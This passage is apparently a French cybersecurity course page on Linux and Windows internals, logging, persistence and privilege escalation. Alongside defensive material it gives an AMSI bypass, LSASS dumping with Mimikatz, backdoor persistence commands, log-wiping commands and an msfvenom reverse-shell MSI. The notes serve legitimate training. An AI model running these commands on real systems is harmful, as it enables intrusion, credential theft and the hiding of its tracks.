# SeBackupPrivilege        → lecture de fichiers protégés
# SeRestorePrivilege       → écriture dans des emplacements protégés
```

---

## 8. Linux / Fondamentaux et sécurité

### Distributions et environnements

```
Familles principales :

Debian-based     : Debian, Ubuntu, Kali, Mint
                   → apt, dpkg

Red Hat-based    : RHEL, CentOS, Fedora, Rocky Linux
                   → dnf, rpm, yum

Arch-based       : Arch, Manjaro
                   → pacman

Alpine           : minimaliste, utilisé dans Docker
                   → apk
```

### Shells

Le shell est l'interface CLI. Plusieurs disponibles :

```bash
# Voir mon shell actuel
echo $SHELL

# Shells courants
/bin/sh       # POSIX shell minimal
/bin/bash     # Bourne Again Shell (standard Linux)
/bin/zsh      # Z shell (plus moderne)
/bin/fish     # Friendly Interactive Shell
/bin/dash     # Debian Almquist Shell
```

### Commandes essentielles

```bash
# Navigation
pwd                   # Répertoire courant
cd /chemin            # Changer de répertoire
ls -la                # Lister fichiers (avec cachés)
find / -name "*.conf" # Chercher des fichiers

# Manipulation de fichiers
cat fichier           # Afficher le contenu
less fichier          # Pagination
head -n 20 fichier    # 20 premières lignes
tail -f /var/log/...  # Suivre les logs en live
grep "pattern" fichier # Chercher dans le fichier
sed 's/old/new/g'     # Remplacer
awk '{print $1}'      # Extraire des colonnes

# Permissions
chmod 755 script.sh   # Changer permissions
chown user:group file # Changer propriétaire
sudo commande         # Exécuter en tant que root

# Processus
ps aux                # Lister les processus
kill -9 1234          # Tuer un processus
top / htop            # Monitor temps réel

# Réseau
ip a                  # Adresses IP (nouveau)
ifconfig              # Idem (ancien)
ss -tunlp             # Ports en écoute
netstat -tunlp        # Idem (ancien)
ping target.com
curl https://target.com
wget https://target.com/file
```

### Sécurité Linux / Mécanismes natifs

**SELinux (Security-Enhanced Linux)** :

Système de contrôle d'accès obligatoire (MAC). Au lieu des permissions UGO classiques (DAC), SELinux applique des politiques strictes.

```bash
# État SELinux
getenforce
# Enforcing : SELinux actif et bloquant
# Permissive : SELinux actif mais log seulement
# Disabled : désactivé

# Voir les contextes SELinux
ls -Z /etc/passwd
# -rw-r--r--. root root system_u:object_r:passwd_file_t:s0 /etc/passwd
```

**AppArmor** :

Alternative à SELinux, plus simple à configurer. Utilisé par Ubuntu.

```bash
# État
sudo aa-status

# Voir les profils
ls /etc/apparmor.d/
```

**Capabilities** :

Système plus granulaire que SUID. Au lieu de donner tous les droits root, on donne une "capability" précise.

```bash
# Lister les capabilities
capsh --print

# Voir les capabilities d'un binaire
getcap /bin/ping
# /bin/ping = cap_net_raw+ep

# Chercher tous les binaires avec capabilities
getcap -r / 2>/dev/null
```

**Impact sécurité** : Comme les SUID, les capabilities mal configurées sont des sources de privilege escalation.

### Cron jobs / Persistance

```bash
# Crontab d'un utilisateur
crontab -l
crontab -e

# Crontab système
cat /etc/crontab
ls /etc/cron.d/
ls /etc/cron.daily/
ls /etc/cron.hourly/

# Format crontab :
# minute heure jour-mois mois jour-semaine commande
# 0 3 * * * /backup.sh           → tous les jours à 3h
# */5 * * * * /script.sh          → toutes les 5 minutes
```

**Impact sécurité** : Si un cron job exécuté par root est éditable par un utilisateur normal, c'est une porte ouverte vers root.

```bash
# En pentest, je cherche les cron jobs éditables
find /etc/cron* -writable 2>/dev/null
find / -name "*.sh" -writable 2>/dev/null
```

### Systemd / Services

Sur les Linux modernes, systemd gère les services.

```bash
# Lister les services
systemctl list-units --type=service

# État d'un service
systemctl status apache2

# Démarrer / Arrêter / Redémarrer
sudo systemctl start apache2
sudo systemctl stop apache2
sudo systemctl restart apache2

# Activer au démarrage
sudo systemctl enable apache2

# Logs d'un service
journalctl -u apache2 -f
```

---

## 9. Windows / Fondamentaux et sécurité

### Versions Windows

```
Client :
- Windows XP, 7, 8.1, 10, 11

Server :
- Windows Server 2003, 2008, 2012, 2016, 2019, 2022

Architecture :
- NT-based (depuis NT 3.1 en 1993)
- 32-bit (x86) ou 64-bit (x64)
```

### Le Registre Windows

Base de données hiérarchique stockant la configuration de l'OS et des applications. Composé de 5 ruches (hives) principales :

```
HKEY_LOCAL_MACHINE (HKLM)         # Config machine
├── SAM                            # Comptes locaux + hashes
├── SECURITY                       # Politiques de sécurité
├── SOFTWARE                       # Apps installées
├── SYSTEM                         # Config système
└── HARDWARE

HKEY_CURRENT_USER (HKCU)          # Config utilisateur courant
HKEY_USERS (HKU)                  # Tous les profils utilisateurs
HKEY_CLASSES_ROOT (HKCR)          # Associations fichiers
HKEY_CURRENT_CONFIG (HKCC)        # Config matériel courante
```

### Outils CLI Windows

**CMD (Command Prompt)** :
```cmd
dir                     # Lister fichiers
cd C:\                  # Changer répertoire
type file.txt           # Afficher contenu
copy src dest           # Copier
move src dest           # Déplacer
del file                # Supprimer
mkdir folder            # Créer dossier
tasklist                # Processus
taskkill /PID 1234 /F   # Tuer processus
ipconfig /all           # Config réseau
netstat -anob           # Connexions réseau
systeminfo              # Infos système
whoami /all             # Mon utilisateur + groupes + privs
```

**PowerShell** (préféré aujourd'hui) :
```powershell
Get-ChildItem           # Équivalent ls
Get-Content file.txt    # Équivalent cat
Get-Process             # Processus
Stop-Process -Id 1234   # Tuer processus
Get-Service             # Services
Get-NetIPAddress        # IPs
Get-NetTCPConnection    # Connexions TCP
Get-LocalUser           # Utilisateurs locaux
Get-EventLog Security   # Event logs
```

### Sécurité Windows / Mécanismes natifs

**UAC (User Account Control)** :

Demande confirmation avant d'élever les privilèges. Introduit avec Vista, contournable via plusieurs techniques (fodhelper, eventvwr, etc.).

**Windows Defender** :

AV intégré depuis Windows 8. EDR avec ATP depuis Windows 10. Détection comportementale + signatures.

**AMSI (Antimalware Scan Interface)** :

Interface qui permet aux applications (PowerShell, Office) de soumettre leur contenu à l'AV avant exécution. Cible privilégiée d'évasion :

```powershell
# Désactivation AMSI (technique connue, souvent patchée)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

**Windows Firewall** :

Pare-feu intégré. Configurable via :
```powershell
Get-NetFirewallRule | Where-Object Enabled -eq True
New-NetFirewallRule -DisplayName "Block X" -Direction Inbound -Action Block
```

**BitLocker** :

Chiffrement complet du disque. Protège les données si la machine est volée.

### LSASS / Le coffre-fort Windows

Local Security Authority Subsystem Service est le processus qui gère l'authentification. Il garde en mémoire :
- Les hashes NTLM des utilisateurs connectés
- Les tickets Kerberos
- Les mots de passe en clair (parfois, selon config)

**C'est la cible numéro 1 de Mimikatz**. Dumper LSASS = obtenir tous les credentials des sessions actives.

```cmd
# Dump LSASS (Administrator requis)
procdump.exe -ma lsass.exe lsass.dmp

# Analyse offline avec Mimikatz
mimikatz.exe
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

**Protections** :
- **Credential Guard** (Windows 10+) / LSASS isolé dans un environnement virtualisé
- **LSA Protection** / LSASS protégé contre l'accès en mémoire
- **PPL (Protected Process Light)** / LSASS exécuté comme processus protégé

---

## 10. Boot process et persistance

### Boot Linux moderne

```
1. BIOS/UEFI                          ← Vérification du matériel
2. Bootloader (GRUB)                  ← Choix du kernel
3. Kernel Linux                       ← Chargement en RAM
4. initramfs                          ← Système temporaire pour mounter le vrai root
5. init system (systemd)              ← Premier processus user space (PID 1)
6. Services systemd                   ← SSH, network, etc.
7. Login (gdm, sddm, getty)           ← Écran de connexion
```

### Boot Windows

```
1. BIOS/UEFI
2. Windows Boot Manager (bootmgr)
3. Windows Loader (winload.exe)
4. Kernel (ntoskrnl.exe)
5. Session Manager (smss.exe)
6. csrss.exe + winlogon.exe
7. services.exe + lsass.exe
8. userinit.exe + explorer.exe
```

### Persistence techniques (Red Team)

**Linux** :

```bash
# Crontab
echo "* * * * * /tmp/backdoor.sh" | crontab -

# systemd service
cat > /etc/systemd/system/backdoor.service << EOF
[Unit]
Description=Backdoor
[Service]
ExecStart=/tmp/backdoor.sh
[Install]
WantedBy=multi-user.target
EOF
systemctl enable backdoor.service

# .bashrc / .profile
echo "/tmp/backdoor.sh &" >> ~/.bashrc

# SUID backdoor
cp /bin/bash /tmp/.b
chmod +s /tmp/.b
# /tmp/.b -p donne un shell root si exécuté par root

# SSH authorized_keys
echo "ssh-rsa AAAAB3N..." >> ~/.ssh/authorized_keys
```

**Windows** :

```cmd
# Registry Run keys
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v "Updater" /t REG_SZ /d "C:\backdoor.exe"

# Scheduled Task
schtasks /create /sc onlogon /tn "Updater" /tr "C:\backdoor.exe"

# Service Windows
sc create "BackdoorSvc" binpath= "C:\backdoor.exe" start= auto
sc start "BackdoorSvc"

# WMI Event Subscription (très furtif)
# Plus complexe, voir techniques MITRE T1546.003
```

---

## 11. Journalisation et logs

### Linux / Logs principaux

```bash
/var/log/auth.log         # Authentification (Debian)
/var/log/secure           # Authentification (RHEL)
/var/log/syslog           # Logs système généraux (Debian)
/var/log/messages         # Logs système généraux (RHEL)
/var/log/kern.log         # Logs kernel
/var/log/dmesg            # Logs boot
/var/log/wtmp             # Logins (binaire, voir avec `last`)
/var/log/btmp             # Logins échoués (binaire, voir avec `lastb`)
/var/log/apache2/*.log    # Logs Apache
/var/log/nginx/*.log      # Logs Nginx
~/.bash_history           # Historique commandes
```

**journalctl (systemd)** :
```bash
# Tous les logs
journalctl

# Service spécifique
journalctl -u ssh

# Logs depuis le dernier boot
journalctl -b

# Logs en live (-f comme tail)
journalctl -f
```

### Windows / Event Logs

Logs centralisés dans `C:\Windows\System32\winevt\Logs\`.

**Logs principaux** :
- **Security.evtx** / Authentifications, audits
- **System.evtx** / Événements système, drivers
- **Application.evtx** / Applications
- **Setup.evtx** / Installation
- **PowerShell** (Microsoft-Windows-PowerShell/Operational.evtx)
- **Sysmon** (si installé)

**Event IDs critiques à connaître** :

```
Security.evtx :
4624  → Logon réussi
4625  → Logon échoué
4634  → Logoff
4648  → Logon explicite avec credentials
4672  → Attribution de privilèges admin
4720  → Création de compte
4732  → Ajout à un groupe
4768  → TGT Kerberos demandé
4769  → TGS Kerberos demandé
4776  → Validation NTLM

System.evtx :
7045  → Installation de service
7036  → Service démarré/arrêté

Sysmon (extension Microsoft) :
1     → Création de processus
3     → Connexion réseau
7     → Image chargée (DLL)
10    → ProcessAccess (souvent attaque)
11    → File created
13    → Registry modification
```

**Lecture des Event Logs** :

```powershell
# Tous les événements Security
Get-EventLog -LogName Security -Newest 100

# Filtrer par Event ID
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4625}

# En CLI Linux (sur fichier .evtx exporté)
evtx_dump.py Security.evtx
```

### Effacement de traces (Red Team)

**Linux** :
```bash
# Effacer le bash_history
> ~/.bash_history
history -c
unset HISTFILE

# Empêcher le logging des commandes
export HISTFILE=/dev/null

# Effacer auth.log (root requis)
echo "" > /var/log/auth.log

# Effacer entrées wtmp/utmp
utmpdump /var/log/wtmp > /tmp/wtmp.txt
# Éditer le fichier
utmpdump -r /tmp/wtmp.txt > /var/log/wtmp
```

**Windows** :
```cmd
# Effacer un Event Log (Administrator requis)
wevtutil cl Security
wevtutil cl System
wevtutil cl Application

# Effacer l'historique PowerShell
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

**Note importante** : Sur les systèmes correctement monitorés, l'effacement de logs est lui-même un événement loggé centralement (SIEM). Les Red Teamers expérimentés utilisent des techniques plus subtiles (manipulation de timestamps, log poisoning).

---

## 12. Privilege Escalation / Linux et Windows

### Linux PrivEsc / Pistes principales

**1. Sudo misconfiguration** :
```bash
sudo -l
# Si NOPASSWD sur des commandes utiles → exploit via GTFOBins
# Exemple : sudo NOPASSWD sur vim → :!/bin/sh
```

**2. SUID binaries** :
```bash
find / -perm -4000 -user root 2>/dev/null
# Chaque binaire trouvé → vérifier sur GTFOBins
```

**3. Capabilities** :
```bash
getcap -r / 2>/dev/null
# cap_setuid → exploit possible
```

**4. Cron jobs** :
```bash
cat /etc/crontab
ls -la /etc/cron.*
# Si un script root est writable par user → backdoor
```

**5. Kernel exploits** :
```bash
uname -a
# Version kernel ancienne → searchsploit
searchsploit linux kernel 4.4
```

**6. Mots de passe / clés exposés** :
```bash
grep -r "password" /etc 2>/dev/null
grep -r "API_KEY" /home 2>/dev/null
cat ~/.bash_history | grep -i "password"
find / -name "id_rsa" 2>/dev/null
```

**7. Mauvaises permissions** :
```bash
find / -writable -type d 2>/dev/null  # Dossiers writables
find / -name "*.conf" -writable 2>/dev/null
```

**Outils d'énumération automatique** :
- **LinPEAS** : Le standard, exhaustif
- **linenum.sh** : Plus ancien mais efficace
- **linux-exploit-suggester** : Suggère des exploits kernel

```bash
# Téléchargement et exécution LinPEAS
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

### Windows PrivEsc / Pistes principales

**1. Privilèges de mon compte** :
```powershell
whoami /priv
# SeImpersonatePrivilege → Potato attacks (PrintSpoofer, JuicyPotato)
# SeDebugPrivilege → debug LSASS
# SeBackupPrivilege → lecture SAM
# SeLoadDriverPrivilege → charger un driver vulnérable
```

**2. Services mal configurés** :
```powershell
# Services dont je peux modifier le binaire
accesschk.exe -uwcqv "Authenticated Users" *

# Services au path non-quoté (Unquoted Service Path)
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows"
```

**3. Tâches planifiées** :
```powershell
schtasks /query /fo LIST /v
# Chercher des tâches root avec scripts modifiables
```

**4. AlwaysInstallElevated** :
```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Si les deux = 1 → tout MSI s'exécute en SYSTEM
msfvenom -p windows/x64/shell_reverse_tcp LHOST=... LPORT=... -f msi -o exploit.msi
msiexec /quiet /qn /i exploit.msi
```

**5. Credentials en clair** :
```cmd
# Fichiers contenant peut-être des creds
findstr /si password *.txt *.xml *.config 2>nul

# Mots de passe Windows stockés
cmdkey /list

# Wifi
netsh wlan show profile
netsh wlan show profile name="SSID" key=clear
```

**6. Kernel exploits** :
```cmd
systeminfo
# Note la version Windows et les KB installés
# → utiliser Windows-Exploit-Suggester ou Watson
```

**Outils d'énumération automatique** :
- **WinPEAS** : Équivalent Windows de LinPEAS
- **PowerUp.ps1** : Module PowerSploit
- **SharpUp.exe** : Version C# de PowerUp
- **Seatbelt.exe** : Énumération système exhaustive

```powershell
# Exécution WinPEAS
.\winPEASx64.exe
```

---

## 13. Mémo rapide

```
COMPARAISON LINUX / WINDOWS

Concept                  Linux                      Windows
─────────────────────────────────────────────────────────────────────
Superutilisateur         root (UID 0)              Administrator / SYSTEM
Shell par défaut         bash / sh                 cmd / powershell
Permissions              UGO + ACL (POSIX)         ACL (NTFS)
Hashes mots de passe     /etc/shadow                SAM (HKLM\SAM)
Logs principaux          /var/log/                  Event Viewer (.evtx)
Tâches planifiées        cron / systemd timers     Task Scheduler (schtasks)
Services                 systemd                    Services.msc / sc
Persistance shell        ~/.bashrc                  HKCU\Software\...\Run
Élévation                sudo                       UAC + runas
Package manager          apt / dnf / pacman         Add/Remove + winget

OUTILS PRIVESC

Linux  : LinPEAS, linux-exploit-suggester, GTFOBins
Windows: WinPEAS, PowerUp, Seatbelt, Watson, LOLBAS

COMMANDES RAPIDES UTILES

Linux                        Windows
─────────────────────────────────────────
whoami                       whoami
id                           whoami /all
ps aux                       tasklist
ls -la                       dir
cat /etc/passwd              net user
sudo -l                      whoami /priv
uname -a                     systeminfo
ip a                         ipconfig
netstat -tunlp               netstat -anob
find / -perm -4000           accesschk.exe
crontab -l                   schtasks /query

LIEUX SENSIBLES À VÉRIFIER

Linux :
~/.bash_history
~/.ssh/
~/.aws/credentials
/etc/sudoers
/etc/passwd, /etc/shadow
/var/log/auth.log
/tmp/, /var/tmp/

Windows :
C:\Users\<user>\AppData\
C:\Windows\System32\config\SAM
C:\Windows\System32\winevt\Logs\
HKCU\Software\Microsoft\Windows\CurrentVersion\Run
C:\inetpub\wwwroot\ (IIS)
C:\xampp\ (LAMP stack Windows)

RÉFLEXES PENTEST POST-EXPLOITATION

1. whoami / id           → qui suis-je ?
2. Privilèges / sudo -l  → que puis-je faire ?
3. Réseau                → où suis-je ?
4. Énumération auto      → LinPEAS / WinPEAS
5. Cibler une piste      → PrivEsc spécifique
6. Persistance           → cron / Run keys
7. Lateral movement      → autres machines accessibles
```

---

## Références

- **The Linux Programming Interface** / Michael Kerrisk (le livre de référence Linux)
- **Windows Internals** / Mark Russinovich (le livre de référence Windows)
- **GTFOBins** : https://gtfobins.github.io/ (Linux SUID/sudo abuse)
- **LOLBAS** : https://lolbas-project.github.io/ (Windows binaires natifs détournés)
- **HackTricks** : https://book.hacktricks.xyz/
- **PEASS-ng** : https://github.com/peass-ng/PEASS-ng (LinPEAS + WinPEAS)
- **Living Off The Land Binaries** : https://lolbas-project.github.io/
- **MITRE ATT&CK** : https://attack.mitre.org/
- **OWASP Logging Cheat Sheet** : https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html
- **Linux Privilege Escalation** : https://book.hacktricks.xyz/linux-hardening/privilege-escalation
- **Windows Privilege Escalation** : https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation

---

*Notes de formation / Jedha Cybersécurité / Fullstack RNCP Niveau 6.*

***

### 📁 02. Infrastructure & Réseau
* 🛡️ [Renforcement Réseau & Cloisonnement](https://github.com/menardrop-cpu/cybersecurity/wiki/Renforcement-R%C3%A9seau)
* 🌐 [Architecture Durcie (Guide SNG3)](https://github.com/menardrop-cpu/cybersecurity/wiki/R%C3%A9seau-Imp%C3%A9n%C3%A9trable-guide-SNG3)
* 📧 [Sécurité des Mails (SPF, DKIM, DMARC)](https://github.com/menardrop-cpu/cybersecurity/wiki/S%C3%A9curit%C3%A9-des-mails)
* 🐋 [Docker & Isolation de conteneurs](https://github.com/menardrop-cpu/cybersecurity/wiki/Docker)
* 🔄 [CI/CD & Déploiement Continu](https://github.com/menardrop-cpu/cybersecurity/wiki/CI-CD-:-D%C3%A9ploiment-continu)
* 🏗️ [Sécurité des Infrastructures](https://github.com/menardrop-cpu/cybersecurity/wiki/S%C3%A9curit%C3%A9-des-infrastructures)
* 🌐 [Modèle OSI](https://github.com/menardrop-cpu/cybersecurity/wiki/OSI)
* 🔌 [Architecture des Ports Réseau](https://github.com/menardrop-cpu/cybersecurity/wiki/Port)
* 🌐 [Protocoles HTTP & Headers](https://github.com/menardrop-cpu/cybersecurity/wiki/HTTP)

***

### 📁 03. Sécurité Offensive
* 🎯 [Méthodologie CTF & Reconnaissance](https://github.com/menardrop-cpu/cybersecurity/wiki/Capture-The-Flag-Guide)
* 🛡️ [Interception de flux avec Burp Suite](https://github.com/menardrop-cpu/cybersecurity/wiki/BURP)
* 🔓 [Abus de privilèges (SUID/GUID)](https://github.com/menardrop-cpu/cybersecurity/wiki/Exploitation-de-permission)
* ⏳ [Exploitation de Crontabs](https://github.com/menardrop-cpu/cybersecurity/wiki/Exploitation-de-t%C3%A2ches-automatis%C3%A9es)
* ⚙️ [Exploitation de Vulnérabilités Kernel](https://github.com/menardrop-cpu/cybersecurity/wiki/Exploitation-du-noyau)
* 🕸️ [Attaques de Protocoles de Routage](https://github.com/menardrop-cpu/cybersecurity/wiki/Exploitation-R%C3%A9seau)
* 🪟 [Mécanismes d'Authentification Web](https://github.com/menardrop-cpu/cybersecurity/wiki/Authentification-Web)
* 🪲 [Top 10 OWASP & Failles Web](https://github.com/menardrop-cpu/cybersecurity/wiki/Vuln%C3%A9rabilit%C3%A9s-Web)
* 🗄️ [Sécurisation & Injections SQL](https://github.com/menardrop-cpu/cybersecurity/wiki/Base-de-donn%C3%A9es)

***

### 📁 04. Audit, GRC & Intel
* 🕵️‍♂️ [Cartographie Offensive OSINT](https://github.com/menardrop-cpu/cybersecurity/wiki/OSINT)
* 🥷 [Modes Opératoires APT Étatiques](https://github.com/menardrop-cpu/cybersecurity/wiki/Advanced-Persistent-Threat)
* 📊 [Framework MITRE ATT&CK](https://github.com/menardrop-cpu/cybersecurity/wiki/MITRE)
* 👁️ [Centralisation Threat Intel (OpenCTI)](https://github.com/menardrop-cpu/cybersecurity/wiki/OPEN-CTI)
* 🗺️ [Cartographie Macro - Micro - Nexus](https://github.com/menardrop-cpu/cybersecurity/wiki/Wiki-Macro-%E2%80%90-Micro-%E2%80%90-Nexus)

***

### 🛠️ Fiches de Synthèse
* 📑 [Cheatsheet Master](https://github.com/menardrop-cpu/cybersecurity/wiki/Cheatsheet-Master)
* 🗺️ [Stratégie cyber](https://github.com/menardrop-cpu/cybersecurity/wiki/Strategie-cyber)
* 🔧 [Outils](https://github.com/menardrop-cpu/cybersecurity/wiki/Outils)
